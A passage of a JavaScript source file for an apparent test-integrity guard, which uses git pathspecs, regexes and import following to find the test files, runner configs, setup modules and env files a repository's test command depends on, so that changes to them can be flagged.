  ":(glob)**/pytest.ini",
  ":(glob)**/.pytest.ini",
  ":(glob)**/pytest.toml",
  ":(glob)**/.pytest.toml",
  ":(glob)**/pyproject.toml",
  ":(glob)**/setup.cfg",
  ":(glob)**/tox.ini",
]);

/**
 * SOURCE 3 — content. A source file that imports a test or assertion library,
 * or calls a test global, decides what a run asserts wherever it lives. POSIX
 * ERE for `git grep -E` (no `\b`, no `\s`: git's ERE is not PCRE everywhere).
 */
const TEST_LIBRARIES = [
  "node:test", "node:assert", "node:assert/strict", "assert", "assert/strict", "chai", "vitest",
  "@jest/globals", "tape", "ava", "uvu", "uvu/assert", "mocha", "jasmine", "@playwright/test",
  "bun:test", "expect", "power-assert", "should", "tap", "zora", "baretest",
].map((s) => s.replace(/[.^$|()[\]{}*+?\\]/g, "\\$&")).join("|");
export const TEST_CONTENT_MARKERS = Object.freeze([
  `(from|require|import)[[:space:]]*\\(?[[:space:]]*['"](${TEST_LIBRARIES})['"]`,
  "^[[:space:]]*(import|from)[[:space:]]+(pytest|unittest)([[:space:].,]|$)",
  // A test global is called with its title as the first argument; prose
  // ("... it (rule 11)") is not, so the string literal is required.
  "(^|[^A-Za-z0-9_$.])(describe|it|test)\\([[:space:]]*['\"`]",
  "(^|[^A-Za-z0-9_$.])expect\\(",
]);
const SOURCE_PATHSPECS = Object.freeze(
  ["js", "mjs", "cjs", "jsx", "ts", "mts", "cts", "tsx", "py"].map((ext) => `:(glob)**/*.${ext}`),
);

/**
 * The first word of a command segment. A TEST LAUNCHER loads test files this
 * machine reads from its arguments (SOURCE 2) or finds by the conventions in
 * SOURCE 1; an INERT program loads no test file and its arguments are not
 * read. Anything else (`make`, `bash -c`, `cd`, a project binary that is not a
 * tracked JS file) is refused — a program whose files cannot be shown cannot
 * be guarded.
 */
const TEST_LAUNCHERS = new Set([
  "node", "tsx", "ts-node", "bun", "deno", "jest", "vitest", "mocha", "ava", "tape", "tap", "jasmine",
  "uvu", "playwright", "karma", "pytest", "python", "python3",
]);
const INERT_PROGRAMS = new Set(["tsc", "eslint", "prettier", "echo", "exit", "true", "rimraf"]);
/** Launchers that EXECUTE their first file argument as a program (unless told to run tests). */
const SCRIPT_LAUNCHERS = new Set(["node", "tsx", "ts-node", "bun", "deno", "python", "python3"]);
/** Flags whose value is a module loaded before the program — a program too. */
const PRELOAD_FLAGS = new Set(["-r", "--require", "--import", "--loader", "--experimental-loader"]);
/**
 * Flags whose value names a CONFIG or a MODULE the program loads to decide how
 * the tests run (`--config`, a setup file, a preload, a reporter...). A tracked
 * file such a flag names is guarded AND followed like any config
 * (`configClosure`); one absent at base is guarded as a path. Short flags mean
 * different things to different programs (`-c` is jest's config and mocha's
 * colour), so they are read only for the programs listed beside them.
 */
const CONFIG_FLAGS = new Set([
  ...[...PRELOAD_FLAGS].filter((f) => f.startsWith("--")),
  "--config", "--config-file", "--configFile", "--setupFiles", "--setup-files", "--setupFilesAfterEnv",
  "--globalSetup", "--global-setup", "--globalTeardown", "--testEnvironment", "--environment", "--resolver",
  "--testSequencer", "--snapshotResolver", "--testRunner", "--runner", "--file", "--workspace", "--preload",
  "--tsconfig", "--project", "--reporter", "--reporters", "--test-reporter", "--ui", "--setup",
]);
const SHORT_CONFIG_FLAGS = new Map([
  ["-c", new Set(["vitest", "jest", "playwright", "pytest"])],
  ["-C", new Set(["cypress"])],
  ["-r", new Set(["mocha", "node", "tsx", "ts-node", "bun"])],
]);
/** Flags that run code written inline in the command. */
const INLINE_FLAGS = new Set(["-e", "--eval", "-p", "--print", "-c"]);
/** Words that run the NEXT word as the program. */
const WRAPPERS = new Set(["npx", "pnpx", "cross-env", "c8", "nyc", "dotenv"]);
/** Package managers whose `run <name>` (or bare `<name>`) is another script key. */
const SCRIPT_RUNNERS = new Set(["npm", "pnpm", "yarn", "bun"]);
const RUN_ALL = new Set(["run-s", "run-p", "npm-run-all"]);
/** `package.json` keys that configure which files a runner loads. */
const RUNNER_CONFIG_KEYS = ["jest", "mocha", "ava", "tap", "vitest"];
/**
 * Runner settings whose value names a MODULE the runner loads beside the tests
 * (setup files, environments, resolvers, reporters...). A tracked file such a
 * setting names, in package.json's runner keys or in a config file, is
 * guarded and followed (`configClosure`): a setup file can skip or stub a test
 * with no test file edited. `extends` / `presets` / `plugins` are here for the
 * compile configs (babel, tsconfig) that name modules the same way.
 */
const RUNNER_MODULE_KEYS = [
  "setupFiles", "setupFilesAfterEnv", "globalSetup", "globalTeardown", "setupFile", "snapshotResolver",
  "testSequencer", "testEnvironment", "testRunner", "runner", "resolver", "reporters", "preset",
  "moduleNameMapper", "transform", "require", "file", "before", "after", "environment",
  "extends", "presets", "plugins",
];
const RUNNER_MODULE_KEY_RX = new RegExp(`["']?\\b(${RUNNER_MODULE_KEYS.join("|")})\\b["']?[ \\t]*[:=]`, "g");
/** The runner config file names (the first half of `CONFIG_FILE`, whose loads `configClosure` follows). */
const RUNNER_CONFIG_FILE = /(^|\/)(jest\.[^/]*|vitest\.[^/]*|vite\.config\.[^/]*|\.mocharc[^/]*|\.taprc[^/]*|ava\.config\.[^/]*|karma\.conf\.[^/]*|playwright(-ct)?\.config\.[^/]*|cypress\.config\.[^/]*|wdio\.conf\.[^/]*|\.?jasmine\.json)$/;
/**
 * Every config file of the run's inputs whose loads are followed
 * (`configClosure`): the runner configs above, compile configs, the
 * conventional setup files, deno / bun config, and pytest's own ini / toml.
 * `pyproject.toml`, `setup.cfg` and `tox.ini` are guarded whole when the
 * command reaches python but not read: they hold package metadata
 * (`readme = "README.md"`), and reading it would guard prose.
 */
const CONFIG_FILE = new RegExp(`(?:${RUNNER_CONFIG_FILE.source})|(?:(^|/)(babel\\.config\\.[^/]*|\\.babelrc[^/]*|tsconfig[^/]*\\.json|jsconfig[^/]*\\.json|\\.swcrc|setupTests\\.[^/]*|setup-tests\\.[^/]*|deno\\.jsonc?|bunfig\\.toml|\\.?pytest\\.(ini|toml))$)`);
/** Extensions of code a test IMPORTS — the code under test, never guarded as a test's data. */
const CODE_FILE = /\.(m|c)?(j|t)sx?$|\.py$/;

/** `npm init`'s default `scripts.test` — it exits 1 by design and tests nothing. */
const NPM_PLACEHOLDER_TEST = /no test specified/i;
const JS_PROGRAM = /\.(m|c)?(j|t)sx?$/;
/** A named file of these kinds is a program whose loads this machine cannot read. */
const OPAQUE_PROGRAM = /(\.(py|sh|bash|zsh|rb|pl)|(^|\/)[^./]+)$/;

function gitListing(repo, args) {
  try {
    const out = git(repo, args, {
      encoding: "utf8", timeout: 30_000, stdio: ["ignore", "pipe", "pipe"], maxBuffer: 64 * 1024 * 1024,
    });
    return { files: out.split("\0").filter(Boolean) };
  } catch (err) {
    // `git grep` exits 1, with nothing on stderr, when no line matches.
    if (args[0] === "grep" && err?.status === 1 && !String(err?.stderr || "").trim()) return { files: [] };
    return { error: String(err?.stderr || err?.message || err).trim().split("\n")[0].slice(0, 200) };
  }
}

/**
 * The tracked files `TEST_FILE_PATHSPECS` matches in `repo`, or why they could
 * not be listed. `core.fsmonitor` is forced off: a repository's own config may
 * name a program there, and listing files must not run it.
 *
 * @returns {{files: string[]}|{error: string}}
 */
export function trackedTestFiles(repo) {
  return gitListing(repo, ["ls-files", "-z", "--", ...TEST_FILE_PATHSPECS]);
}

function readPackage(repo) {
  try { return JSON.parse(readFileSync(join(repo, "package.json"), "utf8")); } catch { return null; }
}

/**
 * The repository's declared test command, as this machine's own text, or why
 * there is none.
 *
 * @returns {{command: string}|{missing: string}}
 */
export function declaredTestCommand(repo) {
  const pkg = readPackage(repo);
  if (!pkg) return { missing: "the repository has no readable package.json, so it declares no test command this machine runs" };
  const script = pkg?.scripts?.test;
  if (typeof script !== "string" || !script.trim()) {
    return { missing: "package.json declares no scripts.test" };
  }
  if (NPM_PLACEHOLDER_TEST.test(script)) {
    return { missing: "package.json scripts.test is npm's \"no test specified\" placeholder, which tests nothing" };
  }
  return { command: REPO_TESTS_COMMAND };
}

/** Shell words of one script body, split into command segments; quotes removed. */
function shellSegments(body) {
  const segments = [[]];
  let word = null;
  let quote = null;
  const push = () => { if (word !== null) segments[segments.length - 1].push(word); word = null; };
  for (let i = 0; i < body.length; i += 1) {
    const c = body[i];
    if (quote) {
      if (c === quote) quote = null;
      else word = (word ?? "") + c;
      continue;
    }
    if (c === "'" || c === "\"") { quote = c; word = word ?? ""; continue; }
    if (/\s/.test(c)) { push(); continue; }
    if ("&|;()<>".includes(c)) { push(); if (segments[segments.length - 1].length) segments.push([]); continue; }
    word = (word ?? "") + c;
  }
  push();
  return segments.filter((s) => s.length);
}

/** `a/{b,c}/*.{js,ts}` → four patterns. Unnested braces only; nested ones are left as written. */
function expandBraces(pattern) {
  const m = /\{([^{}]*,[^{}]*)\}/.exec(pattern);
  if (!m) return [pattern];
  return m[1].split(",").flatMap((alt) => expandBraces(pattern.slice(0, m.index) + alt + pattern.slice(m.index + m[0].length)));
}

/**
 * Walk the scripts `npm test` executes: `test` with its `pre`/`post`, and every
 * key a segment reaches through `npm run X`, `yarn X`, `run-s X` and the like.
 *
 * @returns {{keys: string[], segments: string[][]}|{refused: string}}
 */
function testScriptChain(scripts) {
  const keys = [];
  const segments = [];
  const queue = ["pretest", "test", "posttest"];
  const seen = new Set();
  while (queue.length) {
    const key = queue.shift();
    if (seen.has(key)) continue;
    seen.add(key);
    const body = scripts[key];
    if (typeof body !== "string") continue;
    if (seen.size > 64) return { refused: "the test command reaches more than 64 package.json scripts" };
    if (/[$`]/.test(body)) {
      return { refused: `scripts.${key} uses shell expansion (\`$\` or a backtick), so the files it runs cannot be read from its text` };
    }
    keys.push(key);
    for (const seg of shellSegments(body)) {
      segments.push(seg);
      const words = seg.filter((w) => !/^[A-Za-z_][A-Za-z0-9_]*=/.test(w));
      const head = words[0];
      if (SCRIPT_RUNNERS.has(head)) {
        let name = words[1];
        if (name === "run" || name === "run-script") name = words[2];
        else if (name === "test" || name === "t") name = "test";
        if (name && typeof scripts[name] === "string") queue.push(`pre${name}`, name, `post${name}`);
      } else if (RUN_ALL.has(head)) {
        for (const w of words.slice(1)) {
          if (w.startsWith("-")) continue;
          const rx = new RegExp("^" + w.replace(/[.+^$|()[\]{}\\]/g, "\\$&").replace(/\*\*/g, "\u0000").replace(/\*/g, "[^:]*").replace(/\u0000/g, ".*") + "$");
          for (const k of Object.keys(scripts)) if (rx.test(k)) queue.push(`pre${k}`, k, `post${k}`);
        }
      }
    }
  }
  return { keys, segments };
}

/** Repo-relative form of a word the script names, or null when it names nothing inside the repo. */
function repoRelative(word) {
  let w = String(word).replace(/^<rootDir>\/?/, "");
  if (w.startsWith("!")) return null;
  if (!w || isAbsolute(w) || w.startsWith("~")) return null;
  w = w.replace(/^(\.\/)+/, "").replace(/\/+$/, "");
  if (w === "" || w === ".") return ".";
  const parts = w.split("/");
  if (parts.some((p) => p === "..")) return null;
  return w;
}

/**
 * Every literal relative module a JS runner program loads, and whether it
 * loads anything by a computed name.
 */
function runnerImports(repo, rel, tracked) {
  let src = "";
  try { src = readFileSync(join(repo, rel), "utf8"); } catch { return { loads: [], computed: false }; }
  const loads = [];
  const literal = /(?:\bfrom|\bimport|\brequire)\s*\(?\s*["'](\.{1,2}\/[^"']+)["']/g;
  for (const m of src.matchAll(literal)) {
    const base = join(dirname(rel), m[1]).split(sep).join("/");
    const found = [base, `${base}.js`, `${base}.mjs`, `${base}.cjs`, `${base}.ts`, `${base}/index.js`].find((c) => tracked.has(c));
    if (found) loads.push(found);
  }
  const computed = /\b(?:import|require)\s*\(\s*(?!["'])[^)\s]/.test(src);
  return { loads, computed };
}

function guardRefusal(why) {
  return { refused: why };
}

/** A tracked file `token` names, read relative to `fromDir` and then to the repo root, with the usual extensions tried. */
function trackedTarget(token, fromDir, tracked) {
  const t = String(token).replace(/^<rootDir>\/?/, "");
  if (!t || t.length > 300 || /[*?{}$]/.test(t) || isAbsolute(t) || t.startsWith("~")) return null;
  const bases = [];
  for (const dir of [fromDir, ""]) {
    const joined = join(dir || ".", t).split(sep).join("/");
    if (joined.startsWith("..")) continue;
    bases.push(joined === "." ? "" : joined);
  }
  for (const b of bases) {
    if (!b) continue;
    const found = [b, `${b}.js`, `${b}.mjs`, `${b}.cjs`, `${b}.ts`, `${b}.mts`, `${b}.cts`, `${b}/index.js`].find((c) => tracked.has(c));
    if (found) return found;
  }
  return null;
}

/** The text after `at` that a setting's value occupies: a bracketed list, a quoted string, a line, or a YAML list under it. */
function settingValue(src, at) {
  const rest = src.slice(at).replace(/^[ \t]*/, "");
  if (rest[0] === "[" || rest[0] === "{") {
    const close = rest[0] === "[" ? "]" : "}";
    let depth = 0;
    for (let i = 0; i < rest.length && i < 4000; i += 1) {
      if (rest[i] === rest[0]) depth += 1;
      else if (rest[i] === close && (depth -= 1) === 0) return rest.slice(0, i + 1);
    }
    return rest.slice(0, 4000);
  }
  const line = rest.split("\n")[0];
  if (line.trim()) return line;
  const list = [];
  for (const l of rest.split("\n").slice(1)) {
    if (!/^[ \t]*-[ \t]/.test(l)) break;
    list.push(l);
  }
  return list.join("\n");
}

/** Tracked files a runner config file's module settings (`RUNNER_MODULE_KEYS`) name. */
function runnerConfigModules(repo, rel, tracked) {
  let src = "";
  try { src = readFileSync(join(repo, rel), "utf8"); } catch { return []; }
  const out = new Set();
  for (const m of src.matchAll(RUNNER_MODULE_KEY_RX)) {
    for (const tok of settingValue(src, m.index + m[0].length).match(/[^\s"'`,[\]{}()]+/g) || []) {
      const hit = trackedTarget(tok.replace(/^-$/, ""), dirname(rel), tracked);
      if (hit) out.add(hit);
    }
  }
  return [...out];
}

/** Every string leaf of a package.json runner key's module settings. */
function packageRunnerModules(value, key = null, out = []) {
  if (typeof value === "string") { if (key === null || RUNNER_MODULE_KEYS.includes(key)) out.push(value); return out; }
  if (Array.isArray(value)) { for (const v of value) packageRunnerModules(v, key, out); return out; }
  if (value && typeof value === "object") {
    for (const [k, v] of Object.entries(value)) {
      // `moduleNameMapper` / `transform` values are the modules; their keys are patterns.
      packageRunnerModules(v, RUNNER_MODULE_KEYS.includes(key) ? key : k, out);
    }
  }
  return out;
}

/**
 * Tracked non-code files a test file names by a literal path — its data. The
 * modules it imports are the code under test and are never added: a guard
 * over `src/tax.js` would make the honest fix a FAIL.
 */
function testDataFiles(repo, rel, tracked) {
  let src = "";
  try {
    if (statSync(join(repo, rel)).size > 1024 * 1024) return [];
    src = readFileSync(join(repo, rel), "utf8");
  } catch { return []; }
  const out = new Set();
  for (const m of src.matchAll(/(["'`])([^"'`\n]{1,300})\1/g)) {
    if (m[1] === "`" && m[2].includes("${")) continue;
    const hit = trackedTarget(m[2], dirname(rel), tracked);
    if (hit && !CODE_FILE.test(hit)) out.add(hit);
  }
  return [...out];
}

/** A specifier's `?query` / `#hash`, which the ESM loader drops before it reads the file. */
function dropQueryHash(spec) {
  return String(spec).replace(/[?#].*$/s, "");
}

/** The file `process.loadEnvFile()`, `dotenv` and the `dotenv` wrapper read when told no name: `./.env` in the cwd. */
const DOT_ENV = ".env";
/** `dotenv` loaded so that it reads `./.env`: `import "dotenv/config"`, `require("dotenv").config()`. */
const DOTENV_IMPORT = /(?:\bfrom|\bimport|\brequire)\s*\(?\s*["']dotenv(?:\/config(?:\.js)?)?["']/;
/** A `-r` / `--require` / `--import` value that is dotenv's own preload. */
const DOTENV_PRELOAD = /^dotenv\/config(?:\.js)?$/;

/**
 * The top-level argument texts of the call whose `(` is at `open`, or null
 * when the call does not close within 4000 characters. Strings, brackets and
 * template literals are skipped whole, so a comma inside one does not split.
 */
function callArgs(src, open) {
  const args = [];
  let cur = "";
  let depth = 0;
  let quote = null;
  for (let i = open + 1; i < src.length && i < open + 4000; i += 1) {
    const c = src[i];
    if (quote) {
      cur += c;
      if (c === "\\") { cur += src[i + 1] ?? ""; i += 1; continue; }
      if (c === quote) quote = null;
      continue;
    }
    if (c === "\"" || c === "'" || c === "`") { quote = c; cur += c; continue; }
    if ("([{".includes(c)) depth += 1;
    else if (")]}".includes(c)) {
      if (depth === 0) {
        if (cur.trim()) args.push(cur.trim());
        return args;
      }
      depth -= 1;
    } else if (c === "," && depth === 0) { args.push(cur.trim()); cur = ""; continue; }
    cur += c;
  }
  return null;
}

/** One argument that is a plain string literal (no `${...}`), as its text; otherwise null. */
function literalArg(arg) {
  const m = /^(["'`])([^"'`\\\n]*)\1$/.exec(String(arg));
  if (!m || (m[1] === "`" && m[2].includes("${"))) return null;
  return m[2];
}

/**
 * Paths a file assembles from literal pieces with `join(...)` / `resolve(...)`
 * (`path.join`, `posix.join`, `path.resolve` alike): the trailing string
 * literals of the call, joined. What comes before them — `__dirname`,
 * `dirname(fileURLToPath(import.meta.url))`, `process.cwd()` — is read as the
 * file's own directory or the repository root, which is where the caller
 * looks (`trackedTarget`, `absentLiteralPaths`). A single literal is the
 * literal rule's already; a piece that is not a literal ends the suffix, and
 * what it names is not followed (said in the bar's header).
 */
function assembledLiteralPaths(src) {
  const out = new Set();
  for (const m of src.matchAll(/\b(?:join|resolve)\s*\(/g)) {
    const args = callArgs(src, m.index + m[0].length - 1);
    if (!args || args.length < 2) continue;
    const pieces = [];
    for (let k = args.length - 1; k >= 0; k -= 1) {
      const lit = literalArg(args[k]);
      if (lit === null) break;
      pieces.unshift(lit);
    }
    if (pieces.length < 2 || pieces.some((p) => !p || /\s/.test(p) || p.startsWith("/"))) continue;
    const joined = posix.join(...pieces);
    if (joined && joined !== "." && joined.length <= 300) out.add(joined);
  }
  return [...out];
}

/**
 * Does this source load an environment file without naming it (`./.env`), or
 * by a name this machine cannot read? `process.loadEnvFile()` with no argument
 * and `dotenv` read `./.env`; `loadEnvFile("<literal>")` is the literal rule's;
 * `loadEnvFile(<anything else>)` is computed.
 */
function envFileLoads(src) {
  let dotEnv = DOTENV_IMPORT.test(src);
  for (const m of src.matchAll(/\bloadEnvFile\s*\(/g)) {
    const args = callArgs(src, m.index + m[0].length - 1);
    if (args === null) return { computed: true };
    if (!args.length) { dotEnv = true; continue; }
    if (literalArg(args[0]) === null) return { computed: true };
  }
  return { dotEnv, computed: false };
}

/**
 * The files a run's CONFIGURATION reaches — not a test's imports (the code
 * under test), but what a runner, compile or setup config file loads to decide
 * which tests run and how. Applied to every config file the inputs hold, to
 * every module a `RUNNER_MODULE_KEYS` setting names, to every config or module
 * the command line names by a `CONFIG_FLAGS` flag (`seeds`), to every runner
 * PROGRAM the command executes (`programs`: followed the same way, but a file
 * in `stop` — one the run loads as a test — is guarded and not followed), and
 * then again to every JS module those load, until nothing new is reached:
 *
 *   · `RUNNER_MODULE_KEYS` settings, by their text (as before);
 *   · every module a JS config loads by a literal specifier — `import`,
 *     `export ... from`, `require(...)`, `require.resolve(...)`,
 *     `import.meta.resolve(...)`. A relative one that is tracked is guarded and
 *     followed; one NOT tracked at base is guarded as a path (with the
 *     extensions a loader tries), so a file the mission CREATES there is a
 *     FAIL; one naming a workspace package of this repository guards that
 *     package's whole directory;
 *   · every literal path string: a tracked non-code file it names is guarded
 *     (its data), and a path base does not hold at all is guarded as a
 *     pathspec (`absentLiteralPaths`), so a file the mission ADDS there —
 *     `existsSync("local.json") ? readFileSync("local.json") : {}` — is a
 *     FAIL.
 *
 * REFUSED: a load by a computed name, a `#` subpath import (resolved through
 * package.json `imports`, which this machine does not map), and a load of the
 * repository's own root package by name — each is a config input this machine
 * cannot show is inside the guard.
 *
 * @returns {{files: Set<string>, specs: Set<string>}|{refused: string}}
 */
function configClosure(repo, seeds, tracked, workspaces, { programs = [], stop = new Set(), dirs = new Set() } = {}) {
  const files = new Set();
  const specs = new Set();
  // A bare name (`utils`) a file writes only in exclusion arrays, and whether
  // every file of the configuration is pure data (`pureConfigData`): both
  // hold, and it is guarded as that exact path, not the directory under it.
  const excludedOnly = new Set();
  let pure = true;
  /** A tracked non-code file a literal names is its data; one base lacks is guarded as the path a mission would add. */
  const literalPath = (text, fromDir, src = null) => {
    const hit = trackedTarget(text, fromDir, tracked);
    if (hit) { if (!CODE_FILE.test(hit)) files.add(hit); return; }
    // A literal path base does not hold is guarded as a pathspec all the
    // same: `git diff base..HEAD -- <path>` sees a file the mission ADDS
    // there (`existsSync("local.json") ? readFileSync("local.json") : {}`).
    const bare = src !== null && !PATH_LIKE.test(text) && onlyInExclusionArrays(src, text);
    for (const p of absentLiteralPaths(text, fromDir, tracked, dirs)) {
      if (bare) excludedOnly.add(p); else specs.add(`:(literal)${p}`);
    }
  };
  // [file, fromProgram]: a file reached from a runner PROGRAM stops at a test
  // file (guarded already; what it imports is the code under test).
  const queue = [...seeds.map((f) => [f, false]), ...programs.map((f) => [f, true])];
  const seen = new Set();
  const literal = /(?:\bfrom|\bimport|\brequire(?:\.resolve)?|\bimport\.meta\.resolve)\s*\(?\s*["']([^"'\n]{1,300})["']/g;
  while (queue.length) {
    const [rel, fromProgram] = queue.shift();
    const key = `${fromProgram ? "p" : "c"}:${rel}`;
    if (seen.has(key) || (fromProgram && seen.has(`c:${rel}`))) continue;
    seen.add(key);
    if (seen.size > 2000) return guardRefusal("the run's configuration loads more than 2000 modules, more than this machine follows");
    const reach = (f) => {
      const next = `${fromProgram ? "p" : "c"}:${f}`;
      if (seen.has(next)) return;
      files.add(f);
      if (fromProgram && stop.has(f)) return;
      queue.push([f, fromProgram]);
    };
    for (const m of runnerConfigModules(repo, rel, tracked)) reach(m);
    let src = "";
    try {
      if (statSync(join(repo, rel)).size > 1024 * 1024) { pure = false; continue; }
      src = readFileSync(join(repo, rel), "utf8");
    } catch { pure = false; continue; }
    if (!pureConfigData(src)) pure = false;
    for (const m of src.matchAll(/(["'`])([^"'`\n]{1,300})\1/g)) {
      if (m[1] === "`" && m[2].includes("${")) continue;
      literalPath(m[2], dirname(rel), src);
    }
    // A path ASSEMBLED from literal pieces names a file no single piece does:
    // `join(dirname(fileURLToPath(import.meta.url)), "opts", "local.json")`.
    for (const p of assembledLiteralPaths(src)) literalPath(p, dirname(rel));
    if (!JS_PROGRAM.test(rel)) continue;
    // An environment file loaded with no name is `./.env` in the run's cwd —
    // the repository root, where npm runs `scripts.test`. No literal names it.
    const env = envFileLoads(src);
    if (env.computed) {
      return guardRefusal(`\`${rel}\` decides how the tests run and loads an environment file by a computed path, so this machine cannot show which file it reads`);
    }
    if (env.dotEnv) specs.add(`:(literal)${DOT_ENV}`);
    if (/\b(?:import|require)\s*\(\s*(?!["'])[^)\s]|\b(?:require\.resolve|import\.meta\.resolve)\s*\(\s*(?!["'])[^)\s]/.test(src)) {
      return guardRefusal(`\`${rel}\` decides how the tests run and loads a module by a computed name, so this machine cannot show which file it loads`);
    }
    for (const m of src.matchAll(literal)) {
      const raw = m[1];
      // The ESM loader resolves a specifier as a URL: `./shared.js?v=1` and
      // `./shared.js#opts` load `./shared.js`. CommonJS reads the suffix as
      // part of the name, so that literal file is guarded too.
      const spec = raw.startsWith("#") ? raw : dropQueryHash(raw);
      if (spec.startsWith("#")) {
        return guardRefusal(`\`${rel}\` decides how the tests run and loads \`${spec.slice(0, 60)}\` through package.json \`imports\`, which this machine does not map to a file`);
      }
      if (spec.startsWith("./") || spec.startsWith("../") || spec === "." || spec === "..") {
        const base = join(dirname(rel), spec).split(sep).join("/");
        if (base.startsWith("..")) continue; // outside the checkout: no commit can change it
        const cands = [base, `${base}.js`, `${base}.mjs`, `${base}.cjs`, `${base}.ts`, `${base}.mts`, `${base}.cts`, `${base}.json`, `${base}/index.js`, `${base}/index.mjs`, `${base}/index.ts`];
        const found = cands.find((c) => tracked.has(c));
        if (found) reach(found);
        else for (const c of cands) specs.add(`:(literal)${c}`);
        if (raw !== spec) {
          const rawBase = join(dirname(rel), raw).split(sep).join("/");
          if (!rawBase.startsWith("..")) specs.add(`:(literal)${rawBase}`);
        }
        continue;
      }
      if (spec.startsWith("/") || /^[a-z]+:/.test(spec)) continue; // absolute or `node:` / URL: not a repository file
      const name = spec.startsWith("@") ? spec.split("/").slice(0, 2).join("/") : spec.split("/")[0];
      const dir = workspaces.get(name);
      if (dir === undefined) continue; // installed from the lockfile, which is guarded
      if (dir === "") {
        return guardRefusal(`\`${rel}\` decides how the tests run and loads the repository's own package \`${name.slice(0, 60)}\` by name, so this machine cannot show which file it loads`);
      }
      specs.add(`:(glob)${dir}/**`);
    }
  }
  // `:(literal)utils` matches utils/** too; `:(glob)util[s]` matches the path `utils` alone.
  for (const p of excludedOnly) specs.add(pure && !/[*?[\]\\]/.test(p) ? `:(glob)${p.slice(0, -1)}[${p.slice(-1)}]` : `:(literal)${p}`);
  return { files, specs };
}

/** An array of plain strings written directly under a literal exclusion key (`coverage.exclude` included). */
const EXCLUSION_ARRAY = /(?<![\w$.])(["']?)(?:exclude|testPathIgnorePatterns|watchPathIgnorePatterns)\1\s*:\s*\[\s*(?:(["'])[^"'`\\\n]*\2\s*(?:,\s*)?)*\]/g;

/** Is every quoted occurrence of `name` in `src` an element of an `EXCLUSION_ARRAY`? */
function onlyInExclusionArrays(src, name) {
  const spans = [...src.matchAll(EXCLUSION_ARRAY)].map((m) => [m.index, m.index + m[0].length]);
  for (const m of src.matchAll(/(["'`])([^"'`\n]{1,300})\1/g)) {
    if (m[2] === name && !spans.some(([a, b]) => m.index > a && m.index < b)) return false;
  }
  return true;
}

/**
 * Is this configuration file PURE DATA — can no code in it read, move or test
 * a value? Outside strings and comments it may hold only object keys,
 * literals, `{}[](),:;`, `export default` / `module.exports =`, and
 * `defineConfig(...)` imported from `vitest/config` or `vite`; and no literal
 * is indexed or called (`{ exclude: [...] }['exclude']`). An allowlist, not a
 * list of the routes known: `Object.values`, `({}).constructor`, a JSON round
 * trip, a member assignment, an fs or child_process load, `getBuiltinModule`
 * and `import(` each fail it without being named.
 */
function pureConfigData(src) {
  const s = src
    .replace(/^\s*import\s*\{\s*defineConfig\s*\}\s*from\s*(["'])(?:vitest\/config|vite)\1\s*;?/gm, " ")
    .replace(/(["'`])(?:\\.|(?!\1)[^\\\n])*\1|\/\/[^\n]*|\/\*[\s\S]*?\*\//g, (t) => (t[0] === "/" ? " " : t[0] === "`" && t.includes("${") ? "@" : "0"))
    .replace(/\bexport\s+default\b|\bmodule\.exports\s*=|\bdefineConfig\s*\(|[A-Za-z_$][\w$]*\s*:|\b(?:true|false|null)\b|\b\d+(?:\.\d+)?\b/g, (t) => (t.endsWith("(") ? " (" : t.endsWith(":") ? " :" : /^\d|^[tfn]/.test(t) ? "0" : " "));
  return /^[\s{}[\](),:;0]*$/.test(s) && !/[0\]})]\s*[[(]|\]\s*:/.test(s);
}

/**
 * The repository paths a literal string in a config could name when base holds
 * nothing there: read relative to the config's directory and to the root (as
 * `trackedTarget` reads it). Only a string written like a path (a slash or a
 * file extension); not a glob, a URL (`file:` included) or `node:` builtin, an
 * absolute or home path, or one that escapes the checkout; and never a path
 * base holds as a file or a directory — a tracked file is `trackedTarget`'s,
 * and a directory base holds is not guarded whole (a config naming `./src`
 * would otherwise guard the code under test). A string that is not a path at
 * all costs one pathspec no commit touches.
 */
function absentLiteralPaths(token, fromDir, tracked, dirs) {
  const t = String(token).replace(/^<rootDir>\/?/, "");
  if (!t || t.length > 300 || /[*?[\]{}$]/.test(t) || /^[A-Za-z][A-Za-z0-9+.-]*:/.test(t) || t.startsWith("!")) return [];
  if (!PATH_LIKE.test(t) && !FILE_NAME_LIKE.test(t)) return [];
  const out = new Set();
  for (const dir of [fromDir, ""]) {
    if (isAbsolute(t) || t.startsWith("~")) break;
    const joined = join(dir || ".", t).split(sep).join("/").replace(/\/+$/, "");
    if (!joined || joined === "." || joined.startsWith("..")) continue;
    if (tracked.has(joined) || dirs.has(joined)) continue;
    out.add(joined);
  }
  return [...out];
}

/** Every directory that holds a tracked file, as a repo-relative path. */
function trackedDirs(tracked) {
  const out = new Set();
  for (const f of tracked) {
    for (let d = dirname(f); d && d !== "." && !out.has(d); d = dirname(d)) out.add(d);
  }
  return out;
}

/** Package names of this repository's own tracked package.json files → their directory ("" for the root). */
function workspacePackages(repo, tracked) {
  const out = new Map();
  for (const f of tracked) {
    if (!/(^|\/)package\.json$/.test(f) || /(^|\/)node_modules\//.test(f)) continue;
    try {
      const name = JSON.parse(readFileSync(join(repo, f), "utf8"))?.name;
      if (typeof name === "string" && name && !out.has(name)) out.set(name, dirname(f) === "." ? "" : dirname(f));
    } catch { /* an unreadable manifest names no package */ }
  }
  return out;
}

/** A word the command names that looks like a path: it has a slash or a file extension. */
const PATH_LIKE = /\/|\.[A-Za-z0-9]{1,8}$/;
/**
 * One path segment with no extension a `PATH_LIKE` test sees — `.flaky-tests`,
 * `QUARANTINE`, `.env-ci` — which a config can read as a file all the same.
 * Guarded as an absent path when a config names it, at the cost of one
 * pathspec no commit touches when the string was not a file name at all.
 */
const FILE_NAME_LIKE = /^\.?[A-Za-z0-9_][A-Za-z0-9_.+-]*$/;

/**
 * Python's own short options, one word each. Python reads `-munittest` as
 * `-m unittest`, `-cCODE` as `-c CODE` and `-Bm x` as `-B -m x`; read whole,
 * those words looked like an unknown flag and stepped past the `-m` and `-c`
 * checks below. Stops at `-m` / `-c` (the rest belongs to the module or the
 * code) and at the first non-option word (the script and its arguments).
 */
const PYTHON_VALUE_OPTS = new Set(["c", "m", "W", "X"]);
function splitPythonArgs(args) {
  const out = [];
  for (let k = 0; k < args.length; k += 1) {
    const a = args[k];
    if (a === "--" || !a.startsWith("-") || a.startsWith("--") || a.length < 2) { out.push(...args.slice(k)); return out; }
    let stop = false;
    for (let c = 1; c < a.length; c += 1) {
      const ch = a[c];
      out.push(`-${ch}`);
      if (PYTHON_VALUE_OPTS.has(ch)) {
        if (c + 1 < a.length) out.push(a.slice(c + 1));
        else if (k + 1 < args.length) { out.push(args[k + 1]); k += 1; }
        stop = ch === "c" || ch === "m";
        break;
      }
